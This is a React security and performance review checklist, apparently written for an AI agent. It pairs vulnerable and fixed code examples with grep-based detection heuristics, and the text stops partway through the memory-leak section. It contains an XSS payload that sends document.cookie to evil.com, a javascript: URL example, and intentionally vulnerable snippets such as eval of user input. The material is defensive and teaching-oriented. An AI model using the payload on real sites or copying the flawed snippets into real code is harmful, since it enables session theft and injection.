# React Code Review Guide — Security & Optimization

> **Purpose**: This guide is designed for an AI agent to systematically analyze a React codebase. Scan each section in order, apply the detection heuristics, and produce structured findings.

---

## Table of Contents

- [Part 1 — Security Review Checklist](#part-1--security-review-checklist)
  - [1.1 XSS Prevention](#11-xss-prevention)
  - [1.2 Dependency Security](#12-dependency-security)
  - [1.3 Authentication & Authorization](#13-authentication--authorization)
  - [1.4 Sensitive Data Exposure](#14-sensitive-data-exposure)
  - [1.5 Third-Party Script Safety](#15-third-party-script-safety)
  - [1.6 Content Security Policy (CSP)](#16-content-security-policy-csp)
  - [1.7 API Security](#17-api-security)
  - [1.8 State Management Security](#18-state-management-security)
- [Part 2 — Performance & Optimization Review Checklist](#part-2--performance--optimization-review-checklist)
  - [2.1 Rendering Optimization](#21-rendering-optimization)
  - [2.2 Component Architecture](#22-component-architecture)
  - [2.3 Code Splitting & Lazy Loading](#23-code-splitting--lazy-loading)
  - [2.4 Bundle Size](#24-bundle-size)
  - [2.5 Image & Asset Optimization](#25-image--asset-optimization)
  - [2.6 Network & Data Fetching](#26-network--data-fetching)
  - [2.7 List & Table Rendering](#27-list--table-rendering)
  - [2.8 Memory Leaks](#28-memory-leaks)
  - [2.9 Web Vitals](#29-web-vitals)
- [Part 3 — Agent Instructions](#part-3--agent-instructions)

---

# Part 1 — Security Review Checklist

---

## 1.1 XSS Prevention

Cross-Site Scripting (XSS) is the most common vulnerability in React applications. While React escapes JSX expressions by default, several escape hatches reintroduce risk.

### ✅ Rules

| # | Rule |
|---|------|
| S1.1 | Never pass unsanitized user input to `dangerouslySetInnerHTML`. |
| S1.2 | Never construct `href` or `src` attributes from user input without validating the protocol (block `javascript:`, `data:`, `vbscript:`). |
| S1.3 | Never inject user input into `<script>` tags, inline event handlers, or `style` attributes via string concatenation. |
| S1.4 | Always sanitize HTML content using a trusted library (e.g., DOMPurify) before rendering. |
| S1.5 | Avoid rendering user-controlled Markdown/HTML without server-side or client-side sanitization. |

### ❌ Bad Example — Unsanitized `dangerouslySetInnerHTML`

```jsx
// VULNERABLE: User input goes directly into dangerouslySetInnerHTML
function Comment({ userComment }) {
  return <div dangerouslySetInnerHTML={{ __html: userComment }} />;
}
```

An attacker can submit `<img src="" onerror='document.location="https://evil.com?cookie="+document.cookie'>` and steal cookies.

### ✅ Good Example — Sanitized with DOMPurify

```jsx
import DOMPurify from 'dompurify';

function Comment({ userComment }) {
  const sanitized = DOMPurify.sanitize(userComment);
  return <div dangerouslySetInnerHTML={{ __html: sanitized }} />;
}
```

### ❌ Bad Example — `javascript:` URL Injection

```jsx
// VULNERABLE: User controls the href attribute
function UserLink({ userProvidedUrl }) {
  return <a href={userProvidedUrl}>Visit</a>;
}
// Attacker passes: javascript:alert(document.cookie)
```

### ✅ Good Example — Protocol Validation

```jsx
function UserLink({ userProvidedUrl }) {
  const isValid = /^https?:\/\//i.test(userProvidedUrl);
  const safeUrl = isValid ? userProvidedUrl : '#';
  return <a href={safeUrl}>Visit</a>;
}
```

### 🔍 Detection Heuristics

```
GREP for: dangerouslySetInnerHTML
CHECK: Is the __html value derived from user input, URL params, API responses, or database fields?
FLAG if: No sanitization library (DOMPurify, sanitize-html, xss) is imported in the same file or module.

GREP for: href={, src={, action={
CHECK: Is the value a variable or expression (not a static string)?
FLAG if: No protocol validation / allowlist is applied before assignment.

GREP for: eval(, new Function(, setTimeout(string), setInterval(string)
FLAG: Always flag these as Critical severity.
```

---

## 1.2 Dependency Security

Third-party packages are a major attack surface. A single compromised dependency can inject malicious code into your entire application.

### ✅ Rules

| # | Rule |
|---|------|
| S2.1 | Run `npm audit` (or `yarn audit` / `pnpm audit`) regularly and resolve Critical/High vulnerabilities. |
| S2.2 | Pin dependency versions or use lock files (`package-lock.json`, `yarn.lock`) — never use `*` or `latest` in production. |
| S2.3 | Audit new dependencies before adding them — check download count, last publish date, maintainer reputation, and known CVEs. |
| S2.4 | Remove unused dependencies (`depcheck` or similar). |
| S2.5 | Avoid packages that have been deprecated or unmaintained (no updates for 2+ years). |

### ❌ Bad Example — Wildcard Versions

```json
{
  "dependencies": {
    "lodash": "*",
    "axios": "latest",
    "some-sketchy-package": "^0.0.1"
  }
}
```

### ✅ Good Example — Pinned Versions

```json
{
  "dependencies": {
    "lodash": "4.17.21",
    "axios": "^1.6.7"
  }
}
```

### 🔍 Detection Heuristics

```
PARSE: package.json
FLAG if: Any dependency version is "*" or "latest".
FLAG if: Any dependency has 0 weekly downloads or last publish > 2 years ago (use npm registry API if accessible).

CHECK: Does package-lock.json / yarn.lock exist?
FLAG if: Missing — this means builds are not reproducible.

RUN (if possible): npm audit --json
FLAG: All Critical and High severity advisories.
```

---

## 1.3 Authentication & Authorization

Improper handling of authentication tokens and authorization logic in the frontend is a frequent source of security vulnerabilities.

### ✅ Rules

| # | Rule |
|---|------|
| S3.1 | Never store JWTs or session tokens in `localStorage` or `sessionStorage` — use `httpOnly`, `Secure`, `SameSite=Strict` cookies instead. |
| S3.2 | Never expose tokens in URLs (query parameters or hash fragments). |
| S3.3 | Implement CSRF protection (tokens or `SameSite` cookie attribute) for all state-changing requests. |
| S3.4 | Never trust client-side authorization checks alone — always enforce on the server. Client-side checks are purely UX. |
| S3.5 | Implement token refresh logic with short-lived access tokens and long-lived refresh tokens. |
| S3.6 | Clear all auth state on logout (cookies, in-memory tokens, cached user data). |

### ❌ Bad Example — Token in localStorage

```jsx
// VULNERABLE: localStorage is accessible to any JS running on the page (XSS = token theft)
function login(credentials) {
  const response = await fetch('/api/login', {
    method: 'POST',
    body: JSON.stringify(credentials),
  });
  const { token } = await response.json();
  localStorage.setItem('authToken', token);  // 🔴 Dangerous
}
```

### ✅ Good Example — httpOnly Cookie (server sets it)

```jsx
// The server sets the token as an httpOnly cookie in the response header
// The client simply makes the request with credentials: 'include'
async function login(credentials) {
  const response = await fetch('/api/login', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    credentials: 'include',            // Sends/receives cookies
    body: JSON.stringify(credentials),
  });
  if (!response.ok) throw new Error('Login failed');
  return response.json();               // No token handling in JS
}
```

### ❌ Bad Example — Client-Side Authorization Only

```jsx
// VULNERABLE: Attacker can simply modify this check in DevTools
function AdminPanel() {
  const { user } = useAuth();
  if (user.role !== 'admin') return <Navigate to="/" />;
  // Admin-only content rendered here...
  // But the API endpoints behind this panel have NO server-side role checks!
}
```

### 🔍 Detection Heuristics

```
GREP for: localStorage.setItem, sessionStorage.setItem
CHECK: Is the value being stored a token, JWT, session ID, or auth-related data?
FLAG if: Yes — recommend httpOnly cookies.

GREP for: token=, access_token=, jwt= in URL construction
FLAG if: Tokens appear in query strings or hash fragments.

GREP for: user.role, user.isAdmin, currentUser.permissions (client-side checks)
CHECK: Are the corresponding API endpoints also guarded server-side?
FLAG if: No evidence of server-side authorization (this may require manual verification).
```

---

## 1.4 Sensitive Data Exposure

Sensitive information (API keys, secrets, PII) can inadvertently leak through client bundles, logs, or error messages.

### ✅ Rules

| # | Rule |
|---|------|
| S4.1 | Never hardcode API keys, secrets, passwords, or database URLs in frontend source code. |
| S4.2 | Use environment variables prefixed appropriately (`REACT_APP_`, `NEXT_PUBLIC_`, `VITE_`) and understand that these are **embedded into the build** and are NOT secret. |
| S4.3 | Never log sensitive data (tokens, passwords, PII) via `console.log`, `console.error`, or error-tracking services in production. |
| S4.4 | Ensure `.env` files are listed in `.gitignore`. |
| S4.5 | Strip `console.*` statements in production builds (use a Babel/Terser plugin). |
| S4.6 | Ensure error boundaries do not display stack traces or internal details to end users. |

### ❌ Bad Example — Hardcoded API Key

```jsx
// VULNERABLE: API key is in the source code, visible in the production bundle
const API_KEY = 'sk-live-a1b2c3d4e5f6g7h8i9j0';

function fetchData() {
  return fetch(`https://api.service.com/data?key=${API_KEY}`);
}
```

### ✅ Good Example — Proxied Through Backend

```jsx
// The secret key lives ONLY on the server. The frontend calls your own backend.
function fetchData() {
  return fetch('/api/proxy/data', {
    credentials: 'include',
  });
}
```

### ❌ Bad Example — Logging PII

```jsx
console.log('User logged in:', user); // 🔴 May contain email, name, SSN, etc.
console.log('Request payload:', { password: user.password }); // 🔴 Password in logs
```

### 🔍 Detection Heuristics

```
GREP for: Strings matching API key patterns:
  - /sk[-_]live[-_][a-zA-Z0-9]+/
  - /api[-_]?key\s*[:=]\s*['"][^'"]+['"]/i
  - /secret\s*[:=]\s*['"][^'"]+['"]/i
  - /password\s*[:=]\s*['"][^'"]+['"]/i
FLAG: Always Critical severity.

GREP for: console.log, console.error, console.warn, console.debug
CHECK: Do any of these log variables that could contain tokens, passwords, or PII?
FLAG if: Yes — recommend removal or redaction in production.

CHECK: Does .gitignore include .env, .env.local, .env.production?
FLAG if: Missing.
```

---

## 1.5 Third-Party Script Safety

Loading or executing external scripts introduces supply-chain and XSS risks.

### ✅ Rules

| # | Rule |
|---|------|
| S5.1 | Never use `eval()`, `new Function()`, or `setTimeout`/`setInterval` with string arguments. |
| S5.2 | Add `integrity` (SRI) and `crossorigin` attributes to CDN `<script>` and `<link>` tags. |
| S5.3 | Sandbox third-party `<iframe>` elements with the `sandbox` attribute. |
| S5.4 | Prefer self-hosting critical scripts over loading from external CDNs. |
| S5.5 | Audit any `<script>` tags injected dynamically via `document.createElement('script')`. |

### ❌ Bad Example — `eval` with User Input

```jsx
// CRITICAL VULNERABILITY: Arbitrary code execution
function runUserFormula(formula) {
  return eval(formula);  // Attacker can run any JavaScript
}
```

### ✅ Good Example — Safe Parser

```jsx
import { evaluate } from 'mathjs';

function runUserFormula(formula) {
  // mathjs provides a sandboxed expression parser — no access to globals
  return evaluate(formula);
}
```

### ❌ Bad Example — CDN Without SRI

```html
<!-- VULNERABLE: If the CDN is compromised, malicious code runs on your site -->
<script src="https://cdn.example.com/library.js"></script>
```

### ✅ Good Example — CDN With SRI

```html
<script
  src="https://cdn.example.com/library.js"
  integrity="sha384-abc123..."
  crossorigin="anonymous"
></script>
```

### 🔍 Detection Heuristics

```
GREP for: eval(, new Function(, setTimeout( with string arg, setInterval( with string arg
FLAG: Always Critical severity.

GREP in HTML/JSX for: <script src="http
CHECK: Does the tag have an integrity attribute?
FLAG if: Missing integrity or crossorigin attribute.

GREP for: <iframe
CHECK: Does it have a sandbox attribute?
FLAG if: Missing — especially for third-party embeds.

GREP for: document.createElement('script'), document.createElement("script")
FLAG: Review what src is being set to — flag if dynamic/user-controlled.
```

---

## 1.6 Content Security Policy (CSP)

A strong CSP is one of the most effective defenses against XSS. React apps often inadvertently violate CSP.

### ✅ Rules

| # | Rule |
|---|------|
| S6.1 | Define a `Content-Security-Policy` header on the server (not just `<meta>` tags). |
| S6.2 | Avoid `unsafe-inline` and `unsafe-eval` directives. Use nonces or hashes instead. |
| S6.3 | Restrict `script-src`, `style-src`, `img-src`, `connect-src`, `frame-src` to known origins. |
| S6.4 | Use `report-uri` or `report-to` directives to monitor CSP violations. |
| S6.5 | Ensure inline styles injected by CSS-in-JS libraries (styled-components, Emotion) are compatible with CSP (use nonce-based injection). |

### ❌ Bad Example — Overly Permissive CSP

```
Content-Security-Policy: default-src *; script-src * 'unsafe-inline' 'unsafe-eval';
```

### ✅ Good Example — Restrictive CSP

```
Content-Security-Policy:
  default-src 'self';
  script-src 'self' 'nonce-abc123';
  style-src 'self' 'nonce-abc123';
  img-src 'self' data: https://cdn.yoursite.com;
  connect-src 'self' https://api.yoursite.com;
  frame-src 'none';
  report-uri /csp-report;
```

### 🔍 Detection Heuristics

```
CHECK: Server configuration or meta tags for Content-Security-Policy header.
FLAG if: Missing entirely.
FLAG if: Contains 'unsafe-inline' or 'unsafe-eval'.

GREP for: style= (inline styles in JSX)
NOTE: Inline styles in React use the style prop (object), which is CSP-safe.
FLAG if: Inline styles are injected via string concatenation into HTML.

CHECK: CSS-in-JS library used (styled-components, Emotion, etc.)
FLAG if: No nonce configuration is set up for the library's style injection.
```

---

## 1.7 API Security

Frontend code interacts heavily with APIs. Misconfigurations here expose data and enable attacks.

### ✅ Rules

| # | Rule |
|---|------|
| S7.1 | Always use HTTPS for API calls — never HTTP. |
| S7.2 | Validate and sanitize all data received from APIs before rendering (defense in depth). |
| S7.3 | Set proper CORS headers on the server — avoid `Access-Control-Allow-Origin: *` for authenticated endpoints. |
| S7.4 | Disable GraphQL introspection in production (`introspection: false`). |
| S7.5 | Implement rate limiting and request throttling on the backend for all public endpoints. |
| S7.6 | Handle API errors gracefully — never display raw server error messages to users. |
| S7.7 | Use `AbortController` to cancel abandoned requests and prevent race conditions. |

### ❌ Bad Example — HTTP API Call

```jsx
// VULNERABLE: Data transmitted in plaintext — susceptible to MITM attacks
fetch('http://api.mysite.com/users/me')
  .then(res => res.json())
  .then(data => setUser(data));
```

### ✅ Good Example — HTTPS with Error Handling

```jsx
async function fetchUser() {
  try {
    const res = await fetch('https://api.mysite.com/users/me', {
      credentials: 'include',
    });
    if (!res.ok) throw new Error('Request failed');
    const data = await res.json();
    setUser(data);
  } catch (err) {
    setError('Unable to load user data. Please try again.');
    // Log to monitoring service, NOT console in production
  }
}
```

### 🔍 Detection Heuristics

```
GREP for: fetch('http://, fetch("http://, axios.get('http://, axios.post('http://
FLAG if: Non-HTTPS URL used (except localhost for development).

GREP for: Access-Control-Allow-Origin: * or cors({ origin: '*' }) in server config
FLAG if: Used on authenticated endpoints.

GREP for: introspection: true or missing introspection config in GraphQL server setup
FLAG if: Introspection is enabled in production configuration.

CHECK: Error handling in fetch/axios calls
FLAG if: Raw error.message or error.stack is rendered to the UI.
```

---

## 1.8 State Management Security

Global state stores (Redux, Zustand, Context, Jotai, etc.) can inadvertently hold or persist sensitive data.

### ✅ Rules

| # | Rule |
|---|------|
| S8.1 | Never store raw passwords, full credit card numbers, or SSNs in client-side state. |
| S8.2 | Be cautious with state persistence libraries (redux-persist, zustand persist middleware) — do NOT persist auth tokens or sensitive PII to `localStorage`. |
| S8.3 | Clear sensitive state on logout and session expiry. |
| S8.4 | Disable Redux DevTools in production (or restrict to read-only). |
| S8.5 | Avoid serializing entire user objects with sensitive fields into state when only a subset is needed. |

### ❌ Bad Example — Persisting Sensitive State

```jsx
import { persist } from 'zustand/middleware';

const useAuthStore = create(
  persist(
    (set) => ({
      user: null,
      token: null,           // 🔴 Token persisted to localStorage
      setAuth: (user, token) => set({ user, token }),
    }),
    { name: 'auth-store' }   // Stored in localStorage under key "auth-store"
  )
);
```

### ✅ Good Example — Separate Persistent and Ephemeral State

```jsx
// Persistent store — only non-sensitive preferences
const usePreferencesStore = create(
  persist(
    (set) => ({
      theme: 'dark',
      language: 'en',
      setTheme: (theme) => set({ theme }),
    }),
    { name: 'preferences' }
  )
);

// Ephemeral store — sensitive data stays in memory only
const useAuthStore = create((set) => ({
  user: null,
  setUser: (user) => set({ user }),
  clearAuth: () => set({ user: null }),
}));
```

### 🔍 Detection Heuristics

```
GREP for: persist(, redux-persist, persistStore, persistReducer
CHECK: What keys/slices are being persisted?
FLAG if: auth, token, password, user (with sensitive fields), session are persisted.

GREP for: window.__REDUX_DEVTOOLS_EXTENSION__, composeWithDevTools
CHECK: Is this behind a NODE_ENV !== 'production' guard?
FLAG if: DevTools enabled unconditionally.

CHECK: Logout functionality
FLAG if: State stores are not explicitly cleared/reset on logout.
```

---

# Part 2 — Performance & Optimization Review Checklist

---

## 2.1 Rendering Optimization

Unnecessary re-renders are the #1 performance bottleneck in React applications.

### ✅ Rules

| # | Rule |
|---|------|
| P1.1 | Wrap expensive child components in `React.memo()` when their parent re-renders frequently but their props rarely change. |
| P1.2 | Use `useMemo` to cache expensive computations that depend on specific values. |
| P1.3 | Use `useCallback` to stabilize function references passed as props to memoized children. |
| P1.4 | Avoid creating new objects, arrays, or functions inside JSX — these create new references every render and break `memo`. |
| P1.5 | Avoid unnecessary state — derive values from existing state/props instead of storing duplicates. |
| P1.6 | Use React DevTools Profiler to identify components that re-render without prop/state changes. |
| P1.7 | If using React Compiler (React 19+), rely on automatic memoization and use `useMemo`/`useCallback` only as escape hatches for fine-grained control. |

### ❌ Bad Example — Inline Object Breaks Memo

```jsx
const MemoizedChild = React.memo(ChildComponent);

function Parent() {
  // 🔴 New object created every render → MemoizedChild re-renders every time
  return <MemoizedChild style={{ color: 'red' }} />;
}
```

### ✅ Good Example — Stable Reference

```jsx
const MemoizedChild = React.memo(ChildComponent);

const stableStyle = { color: 'red' };

function Parent() {
  // ✅ Same object reference across renders
  return <MemoizedChild style={stableStyle} />;
}
```

### ❌ Bad Example — Missing useCallback

```jsx
const MemoizedList = React.memo(List);

function Parent() {
  const [count, setCount] = useState(0);

  // 🔴 New function reference every render → MemoizedList re-renders
  const handleClick = (id) => { console.log(id); };

  return (
    <>
      <button onClick={() => setCount(c => c + 1)}>{count}</button>
      <MemoizedList onClick={handleClick} />
    </>
  );
}
```

### ✅ Good Example — Stabilized with useCallback

```jsx
const MemoizedList = React.memo(List);

function Parent() {
  const [count, setCount] = useState(0);

  // ✅ Stable reference — MemoizedList only re-renders if this function's deps change
  const handleClick = useCallback((id) => { console.log(id); }, []);

  return (
    <>
      <button onClick={() => setCount(c => c + 1)}>{count}</button>
      <MemoizedList onClick={handleClick} />
    </>
  );
}
```

### 🔍 Detection Heuristics

```
GREP for: React.memo(
CHECK: Are the props passed to memoized components stable? Look for:
  - Inline objects: prop={{ ... }}
  - Inline arrays: prop={[ ... ]}
  - Inline functions: prop={() => ...} or prop={function() {}}
FLAG if: Inline values defeat the purpose of memo.

GREP for: useMemo(, useCallback(
CHECK: Dependencies array is correct and minimal.
FLAG if: Empty array [] when it should have dependencies, or dependencies that change every render.

IDENTIFY: Components that re-render frequently (use Profiler data if available).
SUGGEST: memo + useCallback/useMemo for hot paths.
```

---

## 2.2 Component Architecture

How components are structured directly impacts performance, maintainability, and re-render behavior.

### ✅ Rules

| # | Rule |
|---|------|
| P2.1 | Keep components small and focused — each component should have a single responsibility. |
| P2.2 | Co-locate state as close to where it's used as possible — avoid lifting state higher than necessary. |
| P2.3 | Split frequently-changing state from rarely-changing state into separate components. |
| P2.4 | Avoid deeply nested component trees — consider component composition and the "children" pattern. |
| P2.5 | Do not define components inside other components — this recreates the component on every render, destroying state and DOM. |
| P2.6 | Use Context selectively — large contexts with frequently changing values cause all consumers to re-render. |

### ❌ Bad Example — Component Defined Inside Component

```jsx
function Parent() {
  // 🔴 ChildComponent is re-created on every render of Parent
  // Its state is destroyed and DOM is unmounted/remounted each time
  function ChildComponent() {
    const [text, setText] = useState('');
    return <input value={text} onChange={(e) => setText(e.target.value)} />;
  }

  return <ChildComponent />;
}
```

### ✅ Good Example — Component Defined at Module Level

```jsx
// ✅ Defined once at module level — stable identity, state is preserved
function ChildComponent() {
  const [text, setText] = useState('');
  return <input value={text} onChange={(e) => setText(e.target.value)} />;
}

function Parent() {
  return <ChildComponent />;
}
```

### ❌ Bad Example — Context With Mixed Concerns

```jsx
// 🔴 Timer updates every second → ALL consumers re-render every second
const AppContext = React.createContext();

function AppProvider({ children }) {
  const [user, setUser] = useState(null);
  const [theme, setTheme] = useState('dark');
  const [currentTime, setCurrentTime] = useState(Date.now());

  useEffect(() => {
    const id = setInterval(() => setCurrentTime(Date.now()), 1000);
    return () => clearInterval(id);
  }, []);

  return (
    <AppContext.Provider value={{ user, theme, currentTime, setUser, setTheme }}>
      {children}
    </AppContext.Provider>
  );
}
```

### ✅ Good Example — Split Contexts

```jsx
const UserContext = React.createContext();
const ThemeContext = React.createContext();
const TimeContext = React.createContext();

// Components consuming UserContext won't re-render when time ticks
```

### 🔍 Detection Heuristics

```
GREP for: function declarations or const arrow functions INSIDE other component functions
FLAG if: The inner function returns JSX (it's a component defined inside a component).

GREP for: createContext
COUNT: Number of values in each context provider.
FLAG if: A single context mixes rapidly-changing values (timers, animations, form state)
  with static values (user, theme, config).

ANALYZE: Component tree depth
FLAG if: > 10 levels of nesting without composition patterns (children prop).
```

---

## 2.3 Code Splitting & Lazy Loading

Shipping the entire application in a single bundle makes initial load slow. Code splitting defers loading until needed.

### ✅ Rules

| # | Rule |
|---|------|
| P3.1 | Use `React.lazy()` and `<Suspense>` for route-level code splitting. |
| P3.2 | Lazy-load heavy components that are not needed on initial render (modals, charts, editors, admin panels). |
| P3.3 | Split vendor bundles from application code via build tool configuration. |
| P3.4 | Prefetch/preload critical lazy chunks using `<link rel="prefetch">` or router-level prefetching. |
| P3.5 | Provide meaningful fallback UI in `<Suspense>` — never a blank screen. |

### ❌ Bad Example — Everything in One Bundle

```jsx
import HomePage from './pages/HomePage';
import AdminDashboard from './pages/AdminDashboard';   // 🔴 Heavy, rarely visited
import ChartEditor from './pages/ChartEditor';         // 🔴 Very heavy dependency (chart.js)
import Settings from './pages/Settings';

function App() {
  return (
    <Routes>
      <Route path="/" element={<HomePage />} />
      <Route path="/admin" element={<AdminDashboard />} />
      <Route path="/charts" element={<ChartEditor />} />
      <Route path="/settings" element={<Settings />} />
    </Routes>
  );
}
```

### ✅ Good Example — Route-Level Code Splitting

```jsx
import { lazy, Suspense } from 'react';
import LoadingSpinner from './components/LoadingSpinner';

const HomePage = lazy(() => import('./pages/HomePage'));
const AdminDashboard = lazy(() => import('./pages/AdminDashboard'));
const ChartEditor = lazy(() => import('./pages/ChartEditor'));
const Settings = lazy(() => import('./pages/Settings'));

function App() {
  return (
    <Suspense fallback={<LoadingSpinner />}>
      <Routes>
        <Route path="/" element={<HomePage />} />
        <Route path="/admin" element={<AdminDashboard />} />
        <Route path="/charts" element={<ChartEditor />} />
        <Route path="/settings" element={<Settings />} />
      </Routes>
    </Suspense>
  );
}
```

### 🔍 Detection Heuristics

```
GREP for: import ... from './pages/' or import ... from './routes/'
CHECK: Are page-level components statically imported?
FLAG if: More than 3 route-level components are statically imported.

GREP for: React.lazy(, lazy(
CHECK: Is there a <Suspense> wrapper with a fallback?
FLAG if: Missing Suspense or fallback={null}.

ANALYZE: Bundle size (if build output is available)
FLAG if: Single main chunk > 250KB gzipped.
```

---

## 2.4 Bundle Size

Large bundles increase load time, especially on mobile networks. Every KB matters.

### ✅ Rules

| # | Rule |
|---|------|
| P4.1 | Import only what you use — prefer named imports over default imports for tree-shakeable libraries (`import { debounce } from 'lodash-es'` not `import _ from 'lodash'`). |
| P4.2 | Analyze your bundle regularly with `webpack-bundle-analyzer`, `source-map-explorer`, or Vite's `rollup-plugin-visualizer`. |
| P4.3 | Replace heavy libraries with lighter alternatives (e.g., `date-fns` over `moment`, `clsx` over `classnames`). |
| P4.4 | Ensure tree shaking is working — use ESM (`import/export`) not CJS (`require/module.exports`). |
| P4.5 | Set up proper `sideEffects` in `package.json` for custom libraries. |
| P4.6 | Use dynamic `import()` for features used behind conditions (feature flags, admin-only). |

### ❌ Bad Example — Full Library Import

```jsx
import _ from 'lodash';                    // 🔴 Imports entire 70KB library
import moment from 'moment';               // 🔴 Imports 300KB with all locales

const formatted = moment().format('YYYY-MM-DD');
const unique = _.uniq([1, 2, 2, 3]);
```

### ✅ Good Example — Cherry-Picked Imports

```jsx
import { uniq } from 'lodash-es';          // ✅ Only imports ~1KB
import { format } from 'date-fns';         // ✅ Tree-shakeable, ~2KB for format

const formatted = format(new Date(), 'yyyy-MM-dd');
const unique = uniq([1, 2, 2, 3]);
```

### 🔍 Detection Heuristics

```
GREP for: import _ from 'lodash', require('lodash'), import moment from 'moment'
FLAG: Recommend lodash-es with named imports or date-fns/dayjs.

GREP for: require(
FLAG if: Used in frontend source files — suggest ESM imports for tree shaking.

CHECK: package.json for known heavy libraries:
  moment, lodash (not lodash-es), @fortawesome (full set), antd (without babel-plugin-import)
FLAG: Suggest lighter alternatives or optimized imports.
```

---

## 2.5 Image & Asset Optimization

Images are often the largest payload on a page. Unoptimized images destroy Core Web Vitals.

### ✅ Rules

| # | Rule |
|---|------|
| P5.1 | Use next-gen formats (WebP, AVIF) with fallbacks. |
| P5.2 | Lazy load off-screen images (`loading="lazy"` attribute or Intersection Observer). |
| P5.3 | Serve responsive images with `srcSet` and `sizes` attributes. |
| P5.4 | Set explicit `width` and `height` on `<img>` tags to prevent Cumulative Layout Shift (CLS). |
| P5.5 | Compress images during build (imagemin, sharp, or CDN-based optimization). |
| P5.6 | Prefer SVG for icons and simple graphics — inline small SVGs as React components. |
| P5.7 | Use `<picture>` element for art direction and format selection. |

### ❌ Bad Example — Unoptimized Image

```jsx
// 🔴 No dimensions (causes CLS), no lazy loading, uncompressed 5MB PNG
<img src="/photos/hero-banner.png" alt="Hero" />
```

### ✅ Good Example — Optimized Image

```jsx
<picture>
  <source srcSet="/photos/hero-banner.avif" type="image/avif" />
  <source srcSet="/photos/hero-banner.webp" type="image/webp" />
  <img
    src="/photos/hero-banner.jpg"
    alt="Hero banner showing product features"
    width={1200}
    height={600}
    loading="lazy"
    decoding="async"
  />
</picture>
```

### 🔍 Detection Heuristics

```
GREP for: <img
CHECK: Does each <img> have:
  - width and height attributes? FLAG if missing.
  - loading="lazy" for below-the-fold images? FLAG if missing.
  - alt attribute? FLAG if missing (accessibility + SEO).

GREP for: .png", .jpg", .jpeg", .gif" in src attributes
FLAG: Suggest WebP/AVIF formats.

GREP for: <img src= without corresponding <picture> wrapper
FLAG: Medium priority — suggest responsive image strategy.
```

---

## 2.6 Network & Data Fetching

Efficient data fetching reduces time-to-interactive and prevents waterfall requests.

### ✅ Rules

| # | Rule |
|---|------|
| P6.1 | Avoid fetch waterfalls — fetch data in parallel when requests are independent. |
| P6.2 | Implement caching strategies (SWR, React Query / TanStack Query, or built-in `cache()` in RSC). |
| P6.3 | Deduplicate identical requests (most data-fetching libraries handle this automatically). |
| P6.4 | Use pagination or infinite scroll for large data sets — never fetch thousands of records at once. |
| P6.5 | Use `useTransition` to mark non-urgent state updates so the UI remains responsive. |
| P6.6 | Cancel abandoned requests with `AbortController` when the component unmounts or the user navigates away. |
| P6.7 | Implement optimistic updates for better perceived performance. |

### ❌ Bad Example — Sequential Fetch Waterfall

```jsx
function Dashboard() {
  const [user, setUser] = useState(null);
  const [posts, setPosts] = useState([]);
  const [notifications, setNotifications] = useState([]);

  useEffect(() => {
    // 🔴 Waterfall: each request waits for the previous one
    fetch('/api/user').then(r => r.json()).then(user => {
      setUser(user);
      fetch('/api/posts').then(r => r.json()).then(posts => {
        setPosts(posts);
        fetch('/api/notifications').then(r => r.json()).then(setNotifications);
      });
    });
  }, []);
}
```

### ✅ Good Example — Parallel Fetching

```jsx
function Dashboard() {
  const [user, setUser] = useState(null);
  const [posts, setPosts] = useState([]);
  const [notifications, setNotifications] = useState([]);

  useEffect(() => {
    const controller = new AbortController();

    // ✅ All independent requests fire in parallel
    Promise.all([
      fetch('/api/user', { signal: controller.signal }).then(r => r.json()),
      fetch('/api/posts', { signal: controller.signal }).then(r => r.json()),
      fetch('/api/notifications', { signal: controller.signal }).then(r => r.json()),
    ]).then(([user, posts, notifications]) => {
      setUser(user);
      setPosts(posts);
      setNotifications(notifications);
    }).catch(err => {
      if (err.name !== 'AbortError') console.error(err);
    });

    return () => controller.abort(); // ✅ Cleanup on unmount
  }, []);
}
```

### 🔍 Detection Heuristics

```
GREP for: .then( chains inside useEffect with multiple sequential fetches
FLAG: Suggest Promise.all for independent requests.

GREP for: fetch( inside useEffect
CHECK: Is there an AbortController with cleanup in the return function?
FLAG if: Missing abort cleanup — potential memory leak and race condition.

GREP for: useEffect with fetch but no caching library
FLAG: Medium priority — suggest React Query, SWR, or similar for caching.

CHECK: Data set sizes
FLAG if: API calls return 100+ items without pagination parameters.
```

---

## 2.7 List & Table Rendering

Rendering large lists without virtualization causes jank and high memory usage.

### ✅ Rules

| # | Rule |
|---|------|
| P7.1 | Virtualize lists with 100+ items using `react-window`, `react-virtuoso`, or `@tanstack/react-virtual`. |
| P7.2 | Always provide a stable, unique `key` prop — never use array index as key for dynamic lists. |
| P7.3 | Avoid rendering all items and hiding with CSS (`display: none`) — this still runs React's reconciliation. |
| P7.4 | For large tables, use virtualized table solutions with fixed headers. |
| P7.5 | Debounce filtering and sorting operations on large data sets. |

### ❌ Bad Example — Index as Key + No Virtualization

```jsx
function UserList({ users }) {
  // 🔴 10,000 users rendered to the DOM, index as key
  return (
    <ul>
      {users.map((user, index) => (
        <li key={index}>{user.name}</li>   // 🔴 Index key causes issues on reorder
      ))}
    </ul>
  );
}
```

### ✅ Good Example — Virtualized with Stable Keys

```jsx
import { FixedSizeList } from 'react-window';

function UserList({ users }) {
  const Row = ({ index, style }) => (
    <div style={style} key={users[index].id}>
      {users[index].name}
    </div>
  );

  return (
    <FixedSizeList height={600} width="100%" itemCount={users.length} itemSize={50}>
      {Row}
    </FixedSizeList>
  );
}
```

### 🔍 Detection Heuristics

```
GREP for: .map( in JSX
CHECK: Is key={index} or key={i} used?
FLAG if: Yes — recommend stable unique IDs.

CHECK: Is the mapped array potentially large (>100 items)?
FLAG if: No virtualization library is imported.

GREP for: display: 'none' or visibility: 'hidden' applied conditionally to list items
FLAG: Suggest windowing/virtualization instead of CSS hiding.
```

---

## 2.8 Memory Leaks

Memory leaks in React apps commonly stem from missing cleanup in effects.

### ✅ Rules

| # | Rule |
|---|------|
| P8.1 | Every `useEffect` that subscribes (event listeners, WebSocket, intervals, observers) MUST return a cleanup function. |
| P8.2 | Use `AbortController` to cancel `fetch` requests on unmount. |
| P8.3 | Clean up `setTimeout`/`setInterval` with `clearTimeout`/`clearInterval` in effect cleanup. |
| P8.4 | Remove event listeners added via `addEventListener` in cleanup. |
| P8.5 | Disconnect `MutationObserver`, `IntersectionObserver`, and `ResizeObserver` in cleanup. |
| P8.6 | Set state only if the component is still mounted — or better yet, use AbortController to prevent stale updates. |

### ❌ Bad Example — No Cleanup

```jsx
function LivePrice({ symbol }) {
  const [price, setPrice] = useState(null);

  useEffect(() => {
    // 🔴 WebSocket never closed on unmount — memory leak
